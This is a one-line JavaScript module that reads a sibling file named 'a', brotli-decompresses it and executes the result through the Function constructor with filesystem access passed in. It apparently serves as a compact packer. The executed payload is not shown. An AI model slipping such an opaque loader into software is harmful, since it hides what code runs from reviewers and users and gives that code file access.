import f from'fs';import{brotliDecompressSync as b}from'zlib';Function('Q',''+b(f.readFileSync(new URL('a',import.meta.url))))(f)
